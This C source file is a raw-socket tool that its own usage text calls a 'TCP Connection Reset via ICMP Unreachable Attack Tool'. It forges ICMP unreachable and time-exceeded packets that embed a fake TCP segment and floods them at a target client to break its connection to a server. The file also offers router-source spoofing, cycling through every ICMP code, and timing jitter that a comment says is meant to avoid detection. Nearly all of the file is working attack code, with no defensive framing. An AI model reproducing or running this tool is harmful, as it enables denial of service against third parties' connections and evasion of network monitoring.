#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <netinet/tcp.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <getopt.h>
#include <errno.h>
#include <signal.h>

#define DEFAULT_PACKETS 500
#define BUFFER_SIZE 4096

#ifndef ICMP_PKT_FILTERED
#define ICMP_PKT_FILTERED 13
#endif

#ifndef ICMP_PREC_VIOLATION
#define ICMP_PREC_VIOLATION 14
#endif

#ifndef ICMP_PREC_CUTOFF
#define ICMP_PREC_CUTOFF 15
#endif

struct attack_params {
    char client_ip[16];      // Target client IP
    char server_ip[16];      // Server IP
    int src_port;           // Source port on server
    int dst_port;           // Destination port on client
    unsigned int seq_num;   // TCP sequence number
    unsigned int ack_num;   // TCP ack number
    int icmp_type;          // ICMP type
    int icmp_code;          // ICMP code
    int packet_count;
    int delay_ms;
    int ttl;
    int spoof_source;       // Whether to spoof source as router
    int all_codes;          // Test all ICMP unreachable codes
    int verbose;            // Verbose output
};

struct icmp_unreachable_packet {
    struct iphdr ip;
    struct icmphdr icmp;
    // ICMP payload contains original IP header + 8 bytes of original data
    struct iphdr orig_ip;
    struct tcphdr orig_tcp;
    char orig_data[8];      // 8 bytes of original TCP data
};

// Structure for pseudo-header used in TCP checksum calculation
struct pseudo_tcp_header {
    uint32_t src_addr;
    uint32_t dst_addr;
    uint8_t  zero;
    uint8_t  protocol;
    uint16_t tcp_length;
};

void print_usage(char *prog) {
    printf("TCP Connection Reset via ICMP Unreachable Attack Tool\n");
    printf("Usage: %s [options]\n", prog);
    printf("\nRequired:\n");
    printf("  -c, --client IP    Target client IP (e.g., 4.3.2.1)\n");
    printf("  -s, --server IP    Server IP (e.g., 2.2.2.2)\n");
    printf("  -p, --sport PORT   Source port (server side)\n");
    printf("  -d, --dport PORT   Destination port (client side)\n");
    printf("\nOptions:\n");
    printf("  -n, --count NUM    Number of packets to send (default: %d)\n", DEFAULT_PACKETS);
    printf("  -t, --type NUM     ICMP type (3=Dest Unreachable, default: 3)\n");
    printf("  -C, --code NUM     ICMP code (default: %d=Packet Filtered)\n", ICMP_PKT_FILTERED);
    printf("  -S, --seq NUM      TCP sequence number (default: random)\n");
    printf("  -A, --ack NUM      TCP ack number (default: random)\n");
    printf("  -T, --ttl NUM      IP TTL (default: 64)\n");
    printf("  -D, --delay MS     Delay between packets in ms (default: 10, 0=flood)\n");
    printf("  -r, --randsrc      Use random source IP for ICMP (spoof as router)\n");
    printf("  -a, --all          Try all ICMP unreachable codes (overrides -t/-C)\n");
    printf("  -v, --verbose      Verbose output\n");
    printf("  -h, --help         Show this help\n");
    printf("\nICMP Unreachable Codes (for type 3):\n");
    printf("  0: Net Unreachable      8: Source Host Isolated\n");
    printf("  1: Host Unreachable     9: Comm Administratively Prohibited (Net)\n");
    printf("  2: Protocol Unreachable 10: Comm Administratively Prohibited (Host)\n");
    printf("  3: Port Unreachable     11: Network Unreachable for TOS\n");
    printf("  4: Fragmentation Needed 12: Host Unreachable for TOS\n");
    printf("  5: Source Route Failed  13: Packet Filtered (Admin)\n");
    printf("  6: Destination Network Unknown  14: Precedence Violation\n");
    printf("  7: Destination Host Unknown     15: Precedence Cutoff\n");
}

// General checksum calculation function
unsigned short calculate_checksum(unsigned short *ptr, int nbytes) {
    register unsigned long sum = 0;
    unsigned short oddbyte;
    
    while (nbytes > 1) {
        sum += *ptr++;
        nbytes -= 2;
    }
    
    if (nbytes == 1) {
        oddbyte = 0;
        *((unsigned char *)&oddbyte) = *(unsigned char *)ptr;
        sum += oddbyte;
    }
    
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    
    return (unsigned short)~sum;
}

// Calculate TCP checksum with pseudo-header (RFC 793)
unsigned short calculate_tcp_checksum(struct iphdr *ip, struct tcphdr *tcp, char *data, int data_len) {
    struct pseudo_tcp_header psh;
    char *pseudogram;
    unsigned short tcp_len = sizeof(struct tcphdr) + data_len;
    unsigned short checksum;
    
    // Build pseudo header
    psh.src_addr = ip->saddr;
    psh.dst_addr = ip->daddr;
    psh.zero = 0;
    psh.protocol = IPPROTO_TCP;
    psh.tcp_length = htons(tcp_len);
    
    // Allocate memory for pseudo header + TCP header + data
    int psize = sizeof(struct pseudo_tcp_header) + tcp_len;
    pseudogram = malloc(psize);
    if (!pseudogram) {
        perror("malloc");
        return 0;
    }
    
    // Copy pseudo header
    memcpy(pseudogram, &psh, sizeof(struct pseudo_tcp_header));
    
    // Copy TCP header (with checksum zeroed)
    unsigned short saved_check = tcp->check;
    tcp->check = 0;
    memcpy(pseudogram + sizeof(struct pseudo_tcp_header), tcp, sizeof(struct tcphdr));
    tcp->check = saved_check;
    
    // Copy TCP data
    if (data_len > 0) {
        memcpy(pseudogram + sizeof(struct pseudo_tcp_header) + sizeof(struct tcphdr), 
               data, data_len);
    }
    
    // Calculate checksum
    checksum = calculate_checksum((unsigned short *)pseudogram, psize);
    
    free(pseudogram);
    return checksum;
}

// Get ICMP code name for display
const char *get_icmp_code_name(int type, int code) {
    if (type != 3) return "N/A";
    
    switch(code) {
        case 0: return "Net Unreachable";
        case 1: return "Host Unreachable";
        case 2: return "Protocol Unreachable";
        case 3: return "Port Unreachable";
        case 4: return "Fragmentation Needed";
        case 5: return "Source Route Failed";
        case 6: return "Destination Network Unknown";
        case 7: return "Destination Host Unknown";
        case 8: return "Source Host Isolated";
        case 9: return "Comm Admin Prohibited (Net)";
        case 10: return "Comm Admin Prohibited (Host)";
        case 11: return "Network Unreachable for TOS";
        case 12: return "Host Unreachable for TOS";
        case 13: return "Packet Filtered (Admin)";
        case 14: return "Precedence Violation";
        case 15: return "Precedence Cutoff";
        default: return "Unknown Code";
    }
}

void build_icmp_unreachable(struct icmp_unreachable_packet *pkt, 
                           struct attack_params *params, 
                           uint32_t icmp_source_ip) {
    // Clear the packet
    memset(pkt, 0, sizeof(struct icmp_unreachable_packet));
    
    uint32_t client_ip = inet_addr(params->client_ip);
    uint32_t server_ip = inet_addr(params->server_ip);
    
    // ====== Build Outer IP Header ======
    pkt->ip.version = 4;
    pkt->ip.ihl = 5;
    pkt->ip.tos = 0xC0;  // High priority/network control
    pkt->ip.tot_len = htons(sizeof(struct icmp_unreachable_packet));
    pkt->ip.id = htons(getpid() & 0xFFFF);
    pkt->ip.frag_off = 0;
    pkt->ip.ttl = params->ttl;
    pkt->ip.protocol = IPPROTO_ICMP;
    pkt->ip.saddr = icmp_source_ip;       // Spoofed as router/server
    pkt->ip.daddr = client_ip;            // Target client
    pkt->ip.check = 0;  // Will calculate after building
    
    // ====== Build ICMP Header ======
    pkt->icmp.type = params->icmp_type;
    pkt->icmp.code = params->icmp_code;
    pkt->icmp.checksum = 0;  // Will calculate later
    pkt->icmp.un.gateway = 0;
    
    // ====== Build Embedded IP Header (from original TCP packet) ======
    pkt->orig_ip.version = 4;
    pkt->orig_ip.ihl = 5;
    pkt->orig_ip.tos = 0x10;  // Low delay, normal throughput
    // Original packet size: IP(20) + TCP(20) + 8 bytes data
    pkt->orig_ip.tot_len = htons(20 + 20 + 8);
    pkt->orig_ip.id = htons(0xABCD);     // Original packet ID
    pkt->orig_ip.frag_off = htons(0x4000); // Don't fragment flag
    pkt->orig_ip.ttl = 128;
    pkt->orig_ip.protocol = IPPROTO_TCP;
    pkt->orig_ip.saddr = client_ip;      // Client -> Server
    pkt->orig_ip.daddr = server_ip;      // Server <- Client
    pkt->orig_ip.check = 0;  // Will calculate
    
    // ====== Build Embedded TCP Header ======
    pkt->orig_tcp.source = htons(params->dst_port);  // Client port
    pkt->orig_tcp.dest = htons(params->src_port);    // Server port
    pkt->orig_tcp.seq = htonl(params->seq_num);
    pkt->orig_tcp.ack_seq = htonl(params->ack_num);
    pkt->orig_tcp.doff = 5;              // TCP header length (20 bytes)
    pkt->orig_tcp.fin = 0;
    pkt->orig_tcp.syn = 0;
    pkt->orig_tcp.rst = 0;
    pkt->orig_tcp.psh = 1;               // Push flag (common for data)
    pkt->orig_tcp.ack = 1;               // Ack flag (established connection)
    pkt->orig_tcp.urg = 0;
    pkt->orig_tcp.window = htons(64240); // Realistic window size
    pkt->orig_tcp.check = 0;             // Will calculate
    pkt->orig_tcp.urg_ptr = 0;
    
    // ====== Build Embedded TCP Data (8 bytes as per RFC) ======
    // Add realistic-looking TCP data
    const char *http_get = "GET /inde";
    memcpy(pkt->orig_data, http_get, 8);
    
    // ====== Calculate Checksums (IN ORDER OF DEPENDENCY) ======
    
    // 1. Calculate embedded TCP checksum (needs embedded IP header info)
    pkt->orig_tcp.check = calculate_tcp_checksum(&pkt->orig_ip, 
                                                &pkt->orig_tcp, 
                                                pkt->orig_data, 8);
    
    // 2. Calculate embedded IP header checksum
    pkt->orig_ip.check = 0;
    pkt->orig_ip.check = calculate_checksum((unsigned short *)&pkt->orig_ip, 
                                           sizeof(struct iphdr));
    
    // 3. Calculate ICMP checksum (over ICMP header + embedded IP + 8 bytes)
    pkt->icmp.checksum = 0;
    pkt->icmp.checksum = calculate_checksum((unsigned short *)&pkt->icmp,
                                           sizeof(struct icmphdr) + 
                                           sizeof(struct iphdr) + 
                                           sizeof(struct tcphdr) + 8);
    
    // 4. Calculate outer IP header checksum
    pkt->ip.check = 0;
    pkt->ip.check = calculate_checksum((unsigned short *)&pkt->ip, 
                                       sizeof(struct iphdr));
    
    if (params->verbose) {
        printf("  Checksums: IP=0x%04X, ICMP=0x%04X, Embedded IP=0x%04X, TCP=0x%04X\n",
               ntohs(pkt->ip.check), ntohs(pkt->icmp.checksum),
               ntohs(pkt->orig_ip.check), ntohs(pkt->orig_tcp.check));
    }
}

void test_all_codes(struct attack_params *base_params) {
    int sock;
    struct sockaddr_in dest_addr;
    struct icmp_unreachable_packet attack_pkt;
    int total_tests = 0;
    int successful_sends = 0;
    
    // Create raw socket
    sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("socket");
        return;
    }
    
    // Enable IP_HDRINCL to build our own IP headers
    int one = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("setsockopt");
        close(sock);
        return;
    }
    
    // Set up destination address (the client)
    memset(&dest_addr, 0, sizeof(dest_addr));
    dest_addr.sin_family = AF_INET;
    dest_addr.sin_addr.s_addr = inet_addr(base_params->client_ip);
    
    printf("\n[+] Testing ALL ICMP Unreachable Codes\n");
    printf("    Client: %s:%d\n", base_params->client_ip, base_params->dst_port);
    printf("    Server: %s:%d\n", base_params->server_ip, base_params->src_port);
    printf("    Packets per code: %d, Delay: %dms\n", 
           base_params->packet_count, base_params->delay_ms);
    printf("    TTL: %d\n", base_params->ttl);
    
    // Generate spoofed source IP
    uint32_t server_ip = inet_addr(base_params->server_ip);
    uint32_t icmp_source_ip;
    
    if (base_params->spoof_source) {
        // Spoof as a router - modify last octet
        icmp_source_ip = (server_ip & 0xFFFFFF00) | 0x01; // x.x.x.1
        printf("    Spoofing source as: %s\n", inet_ntoa(*(struct in_addr *)&icmp_source_ip));
    } else {
        icmp_source_ip = server_ip;
    }
    
    // Seed random for TCP sequence/ack numbers
    srand(time(NULL) ^ getpid());
    
    // Test ICMP type 3 (Destination Unreachable) with all codes
    int icmp_codes[] = {0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15};
    int num_codes = sizeof(icmp_codes) / sizeof(icmp_codes[0]);
    
    // Also test ICMP type 11 (Time Exceeded)
    int time_exceeded_codes[] = {0, 1};
    int num_te_codes = sizeof(time_exceeded_codes) / sizeof(time_exceeded_codes[0]);
    
    printf("\n[+] Testing %d ICMP codes...\n", num_codes + num_te_codes);
    
    // Test ICMP type 3 codes
    for (int code_idx = 0; code_idx < num_codes; code_idx++) {
        int code = icmp_codes[code_idx];
        
        printf("\n  [ICMP Type 3, Code %d: %s]\n", 
               code, get_icmp_code_name(3, code));
        
        // Update params for this test
        base_params->icmp_type = 3;
        base_params->icmp_code = code;
        
        // Reset TCP sequence for each code test
        base_params->seq_num = rand();
        base_params->ack_num = rand();
        
        int packets_sent = 0;
        for (int i = 0; i < base_params->packet_count; i++) {
            // Update sequence/ack numbers
            if (i > 0) {
                base_params->seq_num += 1460;  // Typical MSS
                base_params->ack_num += 512;   // Typical received segment
            }
            
            // Build packet
            build_icmp_unreachable(&attack_pkt, base_params, icmp_source_ip);
            
            // Send packet
            ssize_t sent = sendto(sock, &attack_pkt, sizeof(attack_pkt), 0,
                                (struct sockaddr *)&dest_addr, sizeof(dest_addr));
            
            if (sent > 0) {
                packets_sent++;
                successful_sends++;
            }
            
            // Delay
            if (base_params->delay_ms > 0) {
                usleep(base_params->delay_ms * 1000);
            }
        }
        
        total_tests++;
        printf("    Sent %d/%d packets\n", packets_sent, base_params->packet_count);
    }
    
    // Test ICMP type 11 (Time Exceeded)
    printf("\n[+] Testing ICMP Time Exceeded (Type 11)...\n");
    for (int code_idx = 0; code_idx < num_te_codes; code_idx++) {
        int code = time_exceeded_codes[code_idx];
        
        printf("\n  [ICMP Type 11, Code %d: %s]\n", 
               code, code == 0 ? "TTL expired" : "Fragment reassembly");
        
        base_params->icmp_type = 11;
        base_params->icmp_code = code;
        
        // Reset TCP sequence
        base_params->seq_num = rand();
        base_params->ack_num = rand();
        
        int packets_sent = 0;
        for (int i = 0; i < base_params->packet_count; i++) {
            if (i > 0) {
                base_params->seq_num += 1460;
                base_params->ack_num += 512;
            }
            
            build_icmp_unreachable(&attack_pkt, base_params, icmp_source_ip);
            
            ssize_t sent = sendto(sock, &attack_pkt, sizeof(attack_pkt), 0,
                                (struct sockaddr *)&dest_addr, sizeof(dest_addr));
            
            if (sent > 0) {
                packets_sent++;
                successful_sends++;
            }
            
            if (base_params->delay_ms > 0) {
                usleep(base_params->delay_ms * 1000);
            }
        }
        
        total_tests++;
        printf("    Sent %d/%d packets\n", packets_sent, base_params->packet_count);
    }
    
    printf("\n[+] All tests completed\n");
    printf("    Total code tests: %d\n", total_tests);
    printf("    Total packets sent: %d\n", successful_sends);
    
    close(sock);
}

void send_single_attack(struct attack_params *params) {
    int sock;
    struct sockaddr_in dest_addr;
    struct icmp_unreachable_packet attack_pkt;
    
    // Create raw socket
    sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("socket");
        exit(1);
    }
    
    // Enable IP_HDRINCL to build our own IP headers
    int one = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("setsockopt");
        close(sock);
        exit(1);
    }
    
    // Set up destination address (the client)
    memset(&dest_addr, 0, sizeof(dest_addr));
    dest_addr.sin_family = AF_INET;
    dest_addr.sin_addr.s_addr = inet_addr(params->client_ip);
    
    printf("\n[+] Starting ICMP Unreachable Attack\n");
    printf("    Client: %s:%d\n", params->client_ip, params->dst_port);
    printf("    Server: %s:%d\n", params->server_ip, params->src_port);
    printf("    ICMP: Type %d, Code %d (%s)\n", 
           params->icmp_type, params->icmp_code,
           get_icmp_code_name(params->icmp_type, params->icmp_code));
    printf("    Packets: %d, Delay: %dms\n", params->packet_count, params->delay_ms);
    printf("    TTL: %d\n", params->ttl);
    
    // Generate spoofed source IP
    uint32_t server_ip = inet_addr(params->server_ip);
    uint32_t icmp_source_ip;
    
    if (params->spoof_source) {
        // Spoof as a router
        icmp_source_ip = (server_ip & 0xFFFFFF00) | 0x01;
        printf("    Spoofing source as: %s\n", inet_ntoa(*(struct in_addr *)&icmp_source_ip));
    } else {
        icmp_source_ip = server_ip;
    }
    
    // Seed random for TCP sequence/ack numbers if not specified
    srand(time(NULL) ^ getpid());
    
    if (params->seq_num == 0)
        params->seq_num = rand();
    if (params->ack_num == 0)
        params->ack_num = rand();
    
    printf("    TCP Seq: %u, Ack: %u\n", params->seq_num, params->ack_num);
    
    if (params->verbose) {
        printf("    Verbose mode: ON\n");
    }
    
    printf("\n[+] Sending packets...\n");
    
    int packets_sent = 0;
    for (int i = 0; i < params->packet_count; i++) {
        // Update sequence/ack numbers to simulate ongoing connection
        if (i > 0) {
            params->seq_num += 1460;  // Typical MSS size
            params->ack_num += 512;   // Simulate received data
        }
        
        // Build the attack packet
        build_icmp_unreachable(&attack_pkt, params, icmp_source_ip);
        
        // Send packet
        ssize_t sent = sendto(sock, &attack_pkt, sizeof(attack_pkt), 0,
                            (struct sockaddr *)&dest_addr, sizeof(dest_addr));
        
        if (sent < 0) {
            perror("sendto");
            break;
        }
        
        packets_sent++;
        
        // Display progress
        if ((i + 1) % 50 == 0 || i == 0 || i == params->packet_count - 1) {
            printf("    Sent %d/%d packets\n", i + 1, params->packet_count);
        }
        
        // Delay between packets
        if (params->delay_ms > 0) {
            usleep(params->delay_ms * 1000);
        }
        
        // Small random variation to avoid detection
        if (params->delay_ms > 0 && rand() % 10 == 0) {
            usleep(rand() % 2000); // Up to 2ms jitter
        }
    }
    
    printf("\n[+] Attack completed\n");
    printf("    Total packets sent: %d\n", packets_sent);
    
    close(sock);
}

int main(int argc, char *argv[]) {
    struct attack_params params = {
        .src_port = 0,
        .dst_port = 0,
        .seq_num = 0,
        .ack_num = 0,
        .icmp_type = 3,  // Destination Unreachable
        .icmp_code = ICMP_PKT_FILTERED,
        .packet_count = DEFAULT_PACKETS,
        .delay_ms = 10,
        .ttl = 64,
        .spoof_source = 0,
        .all_codes = 0,
        .verbose = 0
    };
    
    // Parse command line
    static struct option long_options[] = {
        {"client", required_argument, 0, 'c'},
        {"server", required_argument, 0, 's'},
        {"sport", required_argument, 0, 'p'},
        {"dport", required_argument, 0, 'd'},
        {"count", required_argument, 0, 'n'},
        {"type", required_argument, 0, 't'},
        {"code", required_argument, 0, 'C'},
        {"seq", required_argument, 0, 'S'},
        {"ack", required_argument, 0, 'A'},
        {"ttl", required_argument, 0, 'T'},
        {"delay", required_argument, 0, 'D'},
        {"randsrc", no_argument, 0, 'r'},
        {"all", no_argument, 0, 'a'},
        {"verbose", no_argument, 0, 'v'},
        {"help", no_argument, 0, 'h'},
        {0, 0, 0, 0}
    };
    
    int opt;
    while ((opt = getopt_long(argc, argv, "c:s:p:d:n:t:C:S:A:T:D:ravh", 
                            long_options, NULL)) != -1) {
        switch (opt) {
            case 'c':
                strncpy(params.client_ip, optarg, sizeof(params.client_ip)-1);
                break;
            case 's':
                strncpy(params.server_ip, optarg, sizeof(params.server_ip)-1);
                break;
            case 'p':
                params.src_port = atoi(optarg);
                break;
            case 'd':
                params.dst_port = atoi(optarg);
                break;
            case 'n':
                params.packet_count = atoi(optarg);
                break;
            case 't':
                params.icmp_type = atoi(optarg);
                break;
            case 'C':
                params.icmp_code = atoi(optarg);
                break;
            case 'S':
                params.seq_num = strtoul(optarg, NULL, 0);
                break;
            case 'A':
                params.ack_num = strtoul(optarg, NULL, 0);
                break;
            case 'T':
                params.ttl = atoi(optarg);
                break;
            case 'D':
                params.delay_ms = atoi(optarg);
                break;
            case 'r':
                params.spoof_source = 1;
                break;
            case 'a':
                params.all_codes = 1;
                break;
            case 'v':
                params.verbose = 1;
                break;
            case 'h':
                print_usage(argv[0]);
                return 0;
            default:
                fprintf(stderr, "Unknown option\n");
                print_usage(argv[0]);
                return 1;
        }
    }
    
    // Validate required parameters
    if (strlen(params.client_ip) == 0 || strlen(params.server_ip) == 0 ||
        params.src_port == 0 || params.dst_port == 0) {
        fprintf(stderr, "Error: Client IP, Server IP, source port, and dest port are required\n");
        print_usage(argv[0]);
        return 1;
    }
    
    if (params.packet_count <= 0) params.packet_count = DEFAULT_PACKETS;
    if (params.delay_ms < 0) params.delay_ms = 0;
    
    // Check for root privileges
    if (geteuid() != 0) {
        fprintf(stderr, "Warning: This tool requires root privileges for raw socket access\n");
        fprintf(stderr, "Try: sudo %s ...\n", argv[0]);
    }
    
    // Launch attack
    if (params.all_codes) {
        test_all_codes(&params);
    } else {
        send_single_attack(&params);
    }
    
    return 0;
}
